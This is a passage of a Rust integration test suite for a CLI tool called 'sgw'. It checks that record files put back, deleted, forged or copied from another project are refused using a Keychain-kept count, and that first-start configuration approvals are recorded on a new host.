    assert!(project_file(&f, "sgw.toml").contains("\"jira\" = \"jira@gateway\""));
}

fn text_of(out: &std::process::Output) -> (String, String) {
    text(out)
}

// ---- #818: a record put back -------------------------------------------------------------------

/// #818: `sgw <args…>` on the fixture's project, with the fake Keychain: its exit code, stdout
/// and stderr.
#[cfg(feature = "test-hooks")]
fn on_mac(f: &Fixture, args: &[&str]) -> (Option<i32>, String, String) {
    let out = in_keychain(&mut sgw(f, args)).output().unwrap();
    let (stdout, stderr) = text(&out);
    (out.status.code(), stdout, stderr)
}

/// #818: the fixture's project as `sgw init` writes it, on a Mac (the fake Keychain): the key
/// and the record's count in the Keychain.
#[cfg(feature = "test-hooks")]
fn init_on_mac(f: &Fixture) -> PathBuf {
    let (_, slog) = keychain(f);
    std::fs::remove_dir_all(f.project.join(".devcontainer")).unwrap();
    let (code, _, stderr) = on_mac(f, &["init", f.project.to_str().unwrap()]);
    assert_eq!(code, Some(0), "{stderr}");
    slog
}

/// The count a record's file holds (0 when it holds none).
fn seq_of(record: &[u8]) -> u64 {
    let v: serde_json::Value = serde_json::from_slice(record).unwrap();
    v["record"]["seq"].as_u64().unwrap_or(0)
}

/// #818: every command that reads the host's record says the one it was given, and the ones
/// that act or list stop: a record put back is not believed.
#[cfg(feature = "test-hooks")]
fn refused_everywhere(f: &Fixture, said: &str) {
    let p = f.project.to_str().unwrap();
    // check: said (its exit is the relay's)
    let (_, _, stderr) = on_mac(f, &["check"]);
    assert!(
        stderr.contains(&format!(
            "sgw's record of this project on this host could not be checked: {said}"
        )),
        "{stderr}"
    );
    // verify: a failed item
    let (code, stdout, _) = on_mac(f, &["verify"]);
    assert_eq!(code, Some(1), "{stdout}");
    assert!(stdout.contains(&format!("❌ FAIL: {said}")), "{stdout}");
    // recreate: nothing comes up
    fresh_log(f);
    let (code, _, stderr) = on_mac(f, &["recreate", "--no-unlock"]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(stderr.contains(&format!("sgw: {said}")), "{stderr}");
    assert!(!log(f).contains(" up -d"), "{}", log(f));
    // init, update --apply, and the plugin commands: refused, nothing written
    let tree = || {
        let mut v: Vec<(PathBuf, Vec<u8>)> = walk(&f.project)
            .into_iter()
            .map(|p| {
                let b = std::fs::read(&p).unwrap();
                (p, b)
            })
            .collect();
        v.sort();
        v
    };
    let before = tree();
    for args in [
        &["init", "--force", p][..],
        &["update", "--apply", "--offline", "--force"],
        &["plugin", "list"],
        &["plugin", "install", "confluence"],
        &["plugin", "remove", "jira"],
    ] {
        let (code, stdout, stderr) = on_mac(f, args);
        assert_eq!(code, Some(1), "{args:?}: {stdout}{stderr}");
        assert!(stderr.contains(said), "{args:?}: {stderr}");
    }
    assert!(tree() == before, "the project is as it was");
}

/// Every file under `dir`.
fn walk(dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    for e in std::fs::read_dir(dir).unwrap().flatten() {
        let p = e.path();
        if p.is_dir() {
            out.extend(walk(&p));
        } else {
            out.push(p);
        }
    }
    out
}

/// #818: on macOS each save of the host's record counts one more, and the Keychain keeps the
/// newest count: an older signed record put back, or the record deleted, is refused by check,
/// verify, recreate, init, update and the plugin commands, until `sgw record reset` on the host
/// starts it over. Copies from before the reset stay refused.
#[cfg(feature = "test-hooks")]
#[test]
fn a_record_put_back_or_deleted_is_refused_until_the_host_starts_it_over() {
    let f = fixture();
    init_on_mac(&f);
    let file = record_file_of(&f, &f.project);
    let counts = f._tmp.path().join("keychain.records");
    let newest = || {
        let held: Vec<String> = std::fs::read_dir(&counts)
            .unwrap()
            .flatten()
            .map(|e| std::fs::read_to_string(e.path()).unwrap())
            .collect();
        assert_eq!(held.len(), 1, "one count a project: {held:?}");
        held[0].split(':').next().unwrap().parse::<u64>().unwrap()
    };
    let after_init = std::fs::read(&file).unwrap();
    assert_eq!(seq_of(&after_init), newest());

    // saves keep working, each one count up
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    let installed = std::fs::read(&file).unwrap();
    assert_eq!(seq_of(&installed), seq_of(&after_init) + 1);
    assert_eq!(seq_of(&installed), newest());
    let (code, stdout, stderr) = on_mac(&f, &["plugin", "list"]);
    assert_eq!(code, Some(0), "{stderr}");
    assert!(stdout.contains("jira      jira"), "{stdout}");
    // a change that changes nothing saves nothing
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    assert_eq!(newest(), seq_of(&installed));

    // the record from before the install put back (signed by this host's key: the signature holds)
    std::fs::write(&file, &after_init).unwrap();
    let file_s = file.display().to_string();
    let stale = format!(
        "this host's record of the project ({file_s}) is older (count {}) than the one sgw last saved here (count {}, kept in the Keychain): a copy was put back, and nothing of it is believed. If you put it back yourself, or to start over, run on this host: sgw record reset",
        seq_of(&after_init),
        seq_of(&installed)
    );
    refused_everywhere(&f, &stale);
    assert_eq!(
        std::fs::read(&file).unwrap(),
        after_init,
        "not written over"
    );

    // deleted
    std::fs::remove_file(&file).unwrap();
    let gone = format!(
        "this host's record of the project ({file_s}) is gone, but sgw saved one here (count {}, kept in the Keychain): nothing is believed in its place. To start the record over, run on this host: sgw record reset",
        seq_of(&installed)
    );
    refused_everywhere(&f, &gone);
    assert!(!file.exists());

    // not one sgw signed
    let forged = String::from_utf8(installed.clone())
        .unwrap()
        .replace("\"mac\": \"", "\"mac\": \"0");
    std::fs::write(&file, &forged).unwrap();
    let (_, _, stderr) = on_mac(&f, &["check"]);
    assert!(
        stderr.contains(&format!("this host's record of the project ({file_s}) is not one sgw signed for this project, but sgw saved one here (count {}, kept in the Keychain)", seq_of(&installed))),
        "{stderr}"
    );
    std::fs::remove_file(&file).unwrap();

    // started over on the host: asked, never without a terminal unless --yes
    let (code, _, stderr) = on_mac(&f, &["record", "reset"]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains(
            "Nothing was done. Start it over without a terminal with: sgw record reset --yes"
        ),
        "{stderr}"
    );
    assert!(!file.exists());
    let (code, stdout, stderr) = on_mac(&f, &["record", "reset", "--yes"]);
    assert_eq!(code, Some(0), "{stderr}");
    assert!(stdout.contains("The record was started over."), "{stdout}");
    let reset = std::fs::read(&file).unwrap();
    // counted from the time: above any copy saved while the Keychain did not take its count
    assert!(seq_of(&reset) > 1_700_000_000_000, "{}", seq_of(&reset));
    assert_eq!(seq_of(&reset), newest());
    let (_, _, stderr) = on_mac(&f, &["check"]);
    assert!(
        !stderr.contains("record of this project on this host could not be checked"),
        "{stderr}"
    );
    // nothing of the old one: the plugin is installed again, and holds
    let (code, stdout, _) = on_mac(&f, &["plugin", "list"]);
    assert_eq!(code, Some(0));
    assert!(
        stdout.contains("not installed on this host (sgw.toml has it)"),
        "{stdout}"
    );
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    let again = std::fs::read(&file).unwrap();
    assert!(seq_of(&again) > seq_of(&reset));

    // every copy from before the reset is refused, the newest of them too
    for copy in [&after_init, &installed] {
        std::fs::write(&file, copy).unwrap();
        let (code, _, stderr) = on_mac(&f, &["plugin", "remove", "jira"]);
        assert_eq!(code, Some(1), "{stderr}");
        assert!(
            stderr.contains(&format!(
                "is older (count {}) than the one sgw last saved here (count {}, kept in the Keychain)",
                seq_of(copy),
                seq_of(&again)
            )),
            "{stderr}"
        );
    }
    std::fs::write(&file, &again).unwrap();
    let (code, _, stderr) = on_mac(&f, &["plugin", "remove", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
}

/// #818: a directory made again where a project was has no compose file yet: `sgw init` there is
/// refused for the record, and `sgw record reset` runs there all the same.
#[cfg(feature = "test-hooks")]
#[test]
fn a_record_is_started_over_in_a_directory_with_no_project_yet() {
    let f = fixture();
    init_on_mac(&f);
    let file = record_file_of(&f, &f.project);
    std::fs::remove_dir_all(&f.project).unwrap();
    std::fs::create_dir(&f.project).unwrap();
    std::fs::remove_file(&file).unwrap();
    let p = f.project.to_str().unwrap();
    let (code, _, stderr) = on_mac(&f, &["init", p]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains("is gone, but sgw saved one here"),
        "{stderr}"
    );
    let (code, stdout, stderr) = on_mac(&f, &["record", "reset", "--yes"]);
    assert_eq!(code, Some(0), "{stderr}");
    assert!(
        stdout.contains(&format!("This starts this host's record of {p} over")),
        "{stdout}"
    );
    let (code, _, stderr) = on_mac(&f, &["init", p]);
    assert_eq!(code, Some(0), "{stderr}");
}

/// #818: a Keychain that cannot answer for the count stops what reads or saves the record, as
/// for the key; one that does not keep the count fails the save, and the record saved is still
/// believed (its count is above the Keychain's) until the next save puts the count there.
#[cfg(feature = "test-hooks")]
#[test]
fn a_keychain_that_cannot_keep_the_count_fails_safe() {
    let f = fixture();
    init_on_mac(&f);
    let file = record_file_of(&f, &f.project);
    let before = std::fs::read(&file).unwrap();
    let mut c = sgw(&f, &["plugin", "install", "jira"]);
    in_keychain(&mut c).env("FAKE_KEYCHAIN_LOCKED", "1");
    let out = c.output().unwrap();
    let stderr = text(&out).1;
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(
        stderr.contains("the macOS Keychain did not give sgw the count of this project's record (security: SecKeychainSearchCopyNext: User interaction is not allowed.)"),
        "{stderr}"
    );
    assert_eq!(std::fs::read(&file).unwrap(), before);
    assert!(!project_file(&f, PLUGINS_FILE).contains("jira"));

    let mut c = sgw(&f, &["plugin", "install", "jira"]);
    in_keychain(&mut c).env("FAKE_KEYCHAIN_DROPS_SEQ", "1");
    let out = c.output().unwrap();
    let stderr = text(&out).1;
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(
        stderr.contains("the macOS Keychain did not keep the count of this project's record"),
        "{stderr}"
    );
    let saved = std::fs::read(&file).unwrap();
    assert_eq!(seq_of(&saved), seq_of(&before) + 1);
    // the same command again saves nothing, and the record's count is put in the Keychain as it
    // is read: the record from before the install put back is refused
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    std::fs::write(&file, &before).unwrap();
    let (code, _, stderr) = on_mac(&f, &["plugin", "remove", "jira"]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains(&format!(
            "is older (count {}) than the one sgw last saved here (count {}, kept in the Keychain)",
            seq_of(&before),
            seq_of(&saved)
        )),
        "{stderr}"
    );
    std::fs::write(&file, &saved).unwrap();
    let (code, _, stderr) = on_mac(&f, &["plugin", "remove", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    let held = std::fs::read_dir(f._tmp.path().join("keychain.records"))
        .unwrap()
        .flatten()
        .map(|e| std::fs::read_to_string(e.path()).unwrap())
        .next()
        .unwrap();
    assert!(
        held.starts_with(&format!("{}:", seq_of(&saved) + 1)),
        "{held}"
    );
}

/// #818: off macOS there is no count to keep: the key is a file beside the records, so whatever
/// can put a record back can sign one. A record put back is believed, as before (docs/template.md).
#[test]
fn off_macos_a_record_put_back_is_believed_as_before() {
    let f = fixture();
    init_here(&f);
    let file = record_file_of(&f, &f.project);
    let before = std::fs::read(&file).unwrap();
    let (code, _, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    std::fs::write(&file, &before).unwrap();
    let (code, stdout, stderr) = plugin(&f, &["list"]);
    assert_eq!(code, Some(0), "{stderr}");
    assert!(
        stdout.contains("not installed on this host (sgw.toml has it)"),
        "{stdout}"
    );
    assert!(!f._tmp.path().join("keychain.records").exists());
}

/// #818: what the fake Keychain holds for the fixture's one project.
#[cfg(feature = "test-hooks")]
fn held_count(f: &Fixture) -> (PathBuf, String) {
    let p = std::fs::read_dir(f._tmp.path().join("keychain.records"))
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .next()
        .unwrap();
    let v = std::fs::read_to_string(&p).unwrap();
    (p, v)
}

/// #818: another sgw saves the record between this one's read and its save: nothing is saved
/// over it, and the command says to run again.
#[cfg(feature = "test-hooks")]
#[test]
fn a_record_another_sgw_saved_meanwhile_is_not_saved_over() {
    let f = fixture();
    init_on_mac(&f);
    let file = record_file_of(&f, &f.project);
    let a = std::fs::read(&file).unwrap();
    let (count, a_held) = held_count(&f);
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    let b = f._tmp.path().join("record-b.json");
    std::fs::copy(&file, &b).unwrap();
    let (_, b_held) = held_count(&f);
    // as it was before the other sgw's save
    std::fs::write(&file, &a).unwrap();
    std::fs::write(&count, &a_held).unwrap();
    let reads = f._tmp.path().join("keychain.records.reads");
    std::fs::write(&reads, "0").unwrap();
    let swap = format!("2|{}|{}|{b_held}", b.display(), file.display());
    let out = in_keychain(&mut sgw(&f, &["plugin", "install", "confluence"]))
        .env("FAKE_RECORDS_SWAP", &swap)
        .output()
        .unwrap();
    let stderr = text(&out).1;
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(
        stderr.contains("another sgw saved this host's record of the project while this one ran: nothing was saved. Run the command again"),
        "{stderr}"
    );
    assert_eq!(std::fs::read(&file).unwrap(), std::fs::read(&b).unwrap());
    assert_eq!(held_count(&f).1, b_held);
}

/// #818: another project's record, signed by this host's key, put in this project's place is
/// not this project's: refused.
#[cfg(feature = "test-hooks")]
#[test]
fn another_projects_record_put_in_its_place_is_refused() {
    let f = fixture();
    init_on_mac(&f);
    let other = f._tmp.path().join("other");
    let (code, _, stderr) = on_mac(&f, &["init", other.to_str().unwrap()]);
    assert_eq!(code, Some(0), "{stderr}");
    let file = record_file_of(&f, &f.project);
    std::fs::copy(record_file_of(&f, &other), &file).unwrap();
    let (_, _, stderr) = on_mac(&f, &["check"]);
    assert!(
        stderr.contains("is not one sgw signed for this project, but sgw saved one here"),
        "{stderr}"
    );
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(1), "{stderr}");
}

/// #818: `sgw record reset` keeps the name from a record there that this host signed for the
/// project, and refuses where this host has nothing of the project.
#[cfg(feature = "test-hooks")]
#[test]
fn record_reset_keeps_the_name_and_needs_something_to_reset() {
    let f = fixture();
    keychain(&f);
    let (code, _, stderr) = on_mac(&f, &["record", "reset", "--yes"]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(stderr.contains("nothing to reset here"), "{stderr}");
    assert!(!record_file_of(&f, &f.project).exists());

    std::fs::remove_dir_all(f.project.join(".devcontainer")).unwrap();
    let (code, _, stderr) = on_mac(&f, &["init", f.project.to_str().unwrap()]);
    assert_eq!(code, Some(0), "{stderr}");
    let file = record_file_of(&f, &f.project);
    let a = std::fs::read(&file).unwrap();
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "jira"]);
    assert_eq!(code, Some(0), "{stderr}");
    std::fs::write(&file, &a).unwrap();
    let (code, _, stderr) = on_mac(&f, &["record", "reset", "--yes"]);
    assert_eq!(code, Some(0), "{stderr}");
    let v: serde_json::Value = serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
    assert_eq!(v["record"]["reserved_id"], "proj", "{v}");
    assert!(v["record"]["plugins"].is_null(), "{v}");
    assert!(v["record"]["files"].as_object().unwrap().is_empty(), "{v}");
}

/// #818: volumes adopted in a record later started over, put back: not believed, and adopt
/// refuses before it asks.
#[cfg(feature = "test-hooks")]
#[test]
fn volumes_adopted_in_a_record_put_back_are_not_believed() {
    let f = fixture();
    keychain(&f);
    let mounts = r#"[{"Type":"volume","Name":"pnpm-store-app","Source":"/var/lib/docker/volumes/pnpm-store-app/_data","Destination":"/pnpm","Driver":"local","Mode":"z","RW":true,"Propagation":""}]"#;
    let run = |args: &[&str]| {
        let mut c = sgw(&f, args);
        in_keychain(&mut c)
            .env("FAKE_MOUNTS", mounts)
            .env("FAKE_SHARED", "pnpm-store-app");
        let out = c.output().unwrap();
        let (stdout, stderr) = text(&out);
        (out.status.code(), stdout, stderr)
    };
    let (code, _, stderr) = run(&["volumes", "adopt"]);
    assert_eq!(code, Some(1), "{stderr}");
    let at = stderr.find("--approve ").unwrap() + "--approve ".len();
    let hash = stderr[at..].split_whitespace().next().unwrap().to_string();
    let (code, stdout, stderr) = run(&["volumes", "adopt", "--approve", &hash]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let file = record_file_of(&f, &f.project);
    let adopted = std::fs::read(&file).unwrap();
    let (code, _, stderr) = run(&["record", "reset", "--yes"]);
    assert_eq!(code, Some(0), "{stderr}");
    std::fs::write(&file, &adopted).unwrap();
    let (_, _, stderr) = run(&["check"]);
    assert!(
        stderr.contains("This host's record of the project could not be checked (this host's record of the project"),
        "{stderr}"
    );
    assert!(stderr.contains("is older (count"), "{stderr}");
    let (code, stdout, stderr) = run(&["volumes", "adopt", "--approve", &hash]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(stderr.contains("is older (count"), "{stderr}");
    assert!(!stdout.contains("Adopted"), "{stdout}");
}

/// #818: a save whose count the Keychain did not keep, and a record of the same count saved over
/// it afterwards: the first, put back, has the Keychain's count but not its signature: refused.
#[cfg(feature = "test-hooks")]
#[test]
fn a_record_of_the_keychains_count_but_another_signature_is_refused() {
    let f = fixture();
    init_on_mac(&f);
    let file = record_file_of(&f, &f.project);
    let before = std::fs::read(&file).unwrap();
    let out = in_keychain(&mut sgw(&f, &["plugin", "install", "jira"]))
        .env("FAKE_KEYCHAIN_DROPS_SEQ", "1")
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1), "{}", text(&out).1);
    let dropped = std::fs::read(&file).unwrap();
    // put back before anything read it: its count is the Keychain's
    std::fs::write(&file, &before).unwrap();
    let (code, _, stderr) = on_mac(&f, &["plugin", "install", "confluence"]);
    assert_eq!(code, Some(0), "{stderr}");
    let saved = std::fs::read(&file).unwrap();
    assert_eq!(seq_of(&saved), seq_of(&dropped));
    std::fs::write(&file, &dropped).unwrap();
    let (code, _, stderr) = on_mac(&f, &["plugin", "list"]);
    assert_eq!(code, Some(1), "{stderr}");
    assert!(
        stderr.contains(&format!(
            "has the count sgw last saved here ({}, kept in the Keychain), but is not that record",
            seq_of(&saved)
        )),
        "{stderr}"
    );
}

// ---- #899: the first start on a new host -------------------------------------------------------

/// #899: a project `sgw init` made, its config.yml `CFG_A`; `older`: sgw's post-create.sh as an
/// older sgw wrote it, so `update --apply` has something to write (else the project is current).
fn new_host_project(f: &Fixture, older: bool) -> PathBuf {
    let dir = f._tmp.path().join("upd");
    let out = sgw(f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    if older {
        let text = "#!/bin/sh\n# post-create of an older version\n";
        std::fs::write(dir.join(".devcontainer/scripts/post-create.sh"), text).unwrap();
        record(&dir, ".devcontainer/scripts/post-create.sh", &sha(text));
    }
    let cfg = dir.join(".devcontainer/config");
    std::fs::create_dir_all(&cfg).unwrap();
    std::fs::write(cfg.join("config.yml"), CFG_A).unwrap();
    dir
}

/// #899: `sgw <args>` on that project, on a host without the gateway's data volume (until a
/// `volume create` makes it), the gateway image one with approved configurations.
fn new_host_cmd(f: &Fixture, dir: &Path, args: &[&str]) -> Command {
    let mut c = unsafe_cmd(f, args, "unsafe-a.json");
    c.current_dir(dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .env("FAKE_NO_VOLUME", "1")
        .env_remove("FAKE_NO_CONFIG_APPROVALS");
    c
}

/// The `volume create` lines the fake was given.
fn volume_creates(f: &Fixture) -> Vec<String> {
    log(f)
        .lines()
        .filter(|l| l.starts_with("volume create "))
        .map(str::to_string)
        .collect()
}

/// #899: the issue's run: `update --apply --accept-local --offline` on a new host, both asked on
/// a terminal and answered yes. The data volume is made as compose would make it, both approvals
/// are recorded in it, the first start runs version 1, and `sgw restart` asks nothing after.
#[test]
fn update_apply_on_a_new_host_records_both_approvals_for_the_first_start() {
    let f = fixture();
    let dir = new_host_project(&f, true);
    fresh_log(&f);
    let (shown, stderr, code) = in_terminal(
        new_host_cmd(
            &f,
            &dir,
            &["update", "--apply", "--accept-local", "--offline", "--yes"],
        ),
        "y\ny\n",
    );
    assert_eq!(code, Some(0), "{shown}{stderr}");
    for l in [
        "Approve these settings for upd? [y/N] ",
        "Made the gateway's data volume gateway-data-sgw-sample, as its first start would, to record the approval in.",
        "recorded in the gateway's data volume.",
        "the gateway runs no approved configuration yet",
        "Run this configuration for upd? [y/N] ",
        "Configuration approved as version 1; recorded in the gateway's data volume.",
    ] {
        assert!(shown.contains(l), "{l}: {shown}{stderr}");
    }
    for no in [
        "could not be recorded",
        "could not be read",
        "is not there yet",
        "cannot be read or recorded",
    ] {
        assert!(
            !shown.contains(no) && !stderr.contains(no),
            "{no}: {shown}{stderr}"
        );
    }
    // once, before the first approval was written, with compose's labels for this project
    let creates = volume_creates(&f);
    assert_eq!(creates.len(), 1, "{creates:?}");
    let create = &creates[0];
    assert!(
        create.contains(" --label com.docker.compose.project=upd_devcontainer ")
            && create.contains(" --label com.docker.compose.volume=gateway-data ")
            && create.ends_with(" gateway-data-sgw-sample"),
        "{create}"
    );
    assert!(!create.contains("config-hash"), "{create}");
    let log = log(&f);
    let made = log.find("volume create ").unwrap();
    let added = log.find(" approvals add ").expect(&log);
    assert!(made < added, "{log}");
    assert!(oneshot_line(&log, "add").is_some(), "{log}");
    // the first start: the gateway runs the configuration approved
    assert_eq!(running_config(&f), Some((1, CFG_A.to_string())));

    // and after it, nothing changed: asked nothing (no terminal: it would refuse if it asked)
    fresh_log(&f);
    let out = new_host_cmd(&f, &dir, &["restart"])
        .env_remove("FAKE_PER_SERVICE")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Compose settings that weaken isolation: approved ("),
        "{stdout}"
    );
    assert!(!stderr.contains("--approve"), "{stderr}");
    assert!(!stdout.contains("config.yml changes"), "{stdout}");
    assert!(volume_creates(&f).is_empty());
    assert_eq!(running_config(&f).unwrap().0, 1);
    // what the gateway runs, as verify says it
    let out = new_host_cmd(&f, &dir, &["verify"])
        .env_remove("FAKE_PER_SERVICE")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(
        stdout.contains(
            "OK   configuration: the gateway runs the one approved on the host; config.yml is a request (#793)"
        ) && stdout.contains("WARN: approved on this host: the settings above weaken isolation"),
        "{stdout}{stderr}"
    );
}

/// #899: `sgw init` then `update --apply` on a new host: the files are current, but what the
/// first start runs is asked and recorded all the same (`--approve` and `--approve-config`).
#[test]
fn update_apply_with_current_files_on_a_new_host_still_records_the_approvals() {
    let f = fixture();
    let dir = new_host_project(&f, false);
    let run = |extra: &[&str]| {
        let mut args = vec!["update", "--apply", "--offline", "--yes"];
        args.extend_from_slice(extra);
        new_host_cmd(&f, &dir, &args).output().unwrap()
    };
    let out = run(&[]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Approve them with: sgw update --apply --offline --yes --approve "),
        "{stderr}"
    );
    assert!(!stderr.contains("could not be read"), "{stderr}");
    assert!(volume_creates(&f).is_empty(), "{}", log(&f));
    let h = approve_hash(&stderr);
    let sha = sha256_hex(CFG_A)[..24].to_string();
    let out = run(&["--approve", &h, "--approve-config", &sha]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Made the gateway's data volume gateway-data-sgw-sample"),
        "{stdout}"
    );
    assert!(
        stdout.contains("Configuration approved as version 1"),
        "{stdout}"
    );
    assert_eq!(volume_creates(&f).len(), 1);
    assert_eq!(running_config(&f), Some((1, CFG_A.to_string())));
    // done: the project current, nothing checked or asked again
    fresh_log(&f);
    let out = run(&[]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    assert!(!log(&f).contains("run --rm"), "{}", log(&f));
    assert!(volume_creates(&f).is_empty());
}

/// #899: with the data volume there and config.yml approved on this host, files current:
/// nothing is checked, as before. On a host that has the volume but approved nothing yet (a
/// second host), config.yml is asked and recorded in the volume, which is used as it is.
#[test]
fn update_apply_with_the_data_volume_there_makes_none() {
    let f = fixture();
    let dir = new_host_project(&f, false);
    let run = |extra: &[&str]| {
        let mut args = vec!["update", "--apply", "--offline", "--yes"];
        args.extend_from_slice(extra);
        let mut c = new_host_cmd(&f, &dir, &args);
        c.env_remove("FAKE_NO_VOLUME");
        c.output().unwrap()
    };
    let out = run(&[]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    let h = approve_hash(&stderr);
    let sha = sha256_hex(CFG_A)[..24].to_string();
    let out = run(&["--approve", &h, "--approve-config", &sha]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Configuration approved as version 1"),
        "{stdout}"
    );
    assert!(
        !stdout.contains("Made the gateway's data volume"),
        "{stdout}"
    );
    assert!(volume_creates(&f).is_empty(), "{}", log(&f));
    // approved here: nothing checked, as before
    fresh_log(&f);
    let out = run(&[]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    assert!(!log(&f).contains("run --rm"), "{}", log(&f));
    // docker not answering for the volume: the files current as before
    fresh_log(&f);
    let out = new_host_cmd(&f, &dir, &["update", "--apply", "--offline", "--yes"])
        .env("FAKE_VOLUME_UNANSWERED", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(!log(&f).contains("run --rm"), "{}", log(&f));
}

/// #899: declined on the terminal: nothing is made or recorded, as the run says. Compose's yes
/// and config.yml's no records nothing either: the next run (the files current) asks both again
/// and ends with version 1 approved.
#[test]
fn update_apply_declined_on_a_new_host_makes_and_records_nothing() {
    let f = fixture();
    let dir = new_host_project(&f, false);
    let cmd = || new_host_cmd(&f, &dir, &["update", "--apply", "--offline", "--yes"]);
    let (shown, stderr, code) = in_terminal(cmd(), "n\n");
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(
        stderr.contains("Not approved: nothing was done."),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert!(volume_creates(&f).is_empty(), "{}", log(&f));
    assert!(oneshot_line(&log(&f), "add").is_none());

    let (shown, stderr, code) = in_terminal(cmd(), "y\nn\n");
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(shown.contains("Run this configuration for upd?"), "{shown}");
    assert!(
        stderr.contains("Not approved: nothing was done."),
        "{stderr}"
    );
    assert!(volume_creates(&f).is_empty(), "{}", log(&f));
    assert!(oneshot_line(&log(&f), "add").is_none(), "{}", log(&f));
    assert_eq!(running_config(&f), None);

    fresh_log(&f);
    let (shown, stderr, code) = in_terminal(cmd(), "y\ny\n");
    assert_eq!(code, Some(0), "{shown}{stderr}");
    assert!(shown.contains("Approve these settings for upd?"), "{shown}");
    assert!(shown.contains("Run this configuration for upd?"), "{shown}");
    assert!(
        shown.contains("Configuration approved as version 1"),
        "{shown}"
    );
    assert!(
        shown.contains("recorded in the gateway's data volume."),
        "{shown}"
    );
    assert_eq!(volume_creates(&f).len(), 1);
    assert_eq!(running_config(&f), Some((1, CFG_A.to_string())));
    // and then the project is current: nothing asked
    fresh_log(&f);
    let out = cmd().output().unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    assert!(!log(&f).contains("run --rm"), "{}", log(&f));
}

/// #899: `sgw update` (no --apply) on a new host: current files, and the approval --apply still
/// asks for; once approved, current alone.
#[test]
fn update_dry_run_on_a_new_host_says_the_first_start_is_still_to_approve() {
    let f = fixture();
    let dir = new_host_project(&f, false);
    let out = new_host_cmd(&f, &dir, &["update", "--offline"])
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Everything is up to date.\nThis host has approved no configuration for the gateway yet (a new host, or one never asked): sgw update --apply"),
        "{stdout}"
    );
    let h = approve_hash(
        &text(
            &new_host_cmd(&f, &dir, &["update", "--apply", "--offline", "--yes"])
                .output()
                .unwrap(),
        )
        .1,
    );
    let sha = sha256_hex(CFG_A)[..24].to_string();
    let out = new_host_cmd(
        &f,
        &dir,
        &[
            "update",
            "--apply",
            "--offline",
            "--yes",
            "--approve",
            &h,
            "--approve-config",
            &sha,
        ],
    )
    .output()
    .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let out = new_host_cmd(&f, &dir, &["update", "--offline"])
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    assert!(!stdout.contains("approved no configuration"), "{stdout}");
}

/// #899: the volume cannot be made, docker does not answer for it, or another made it meanwhile
/// (between the look and the create, or between the check and the record):
/// said with what went wrong (the record's own message kept), and the run goes on unrecorded.
#[test]
fn update_apply_on_a_new_host_says_why_nothing_could_be_recorded() {
    for (env, why) in [
        (
            "FAKE_CREATE_FAIL",
            "docker volume create gateway-data-sgw-sample: Error response from daemon: create gateway-data-sgw-sample: permission denied",
        ),
        (
            "FAKE_VOLUME_UNANSWERED",
            "docker volume inspect gateway-data-sgw-sample: Cannot connect to the Docker daemon",
        ),
        (
            "FAKE_CREATE_RACE",
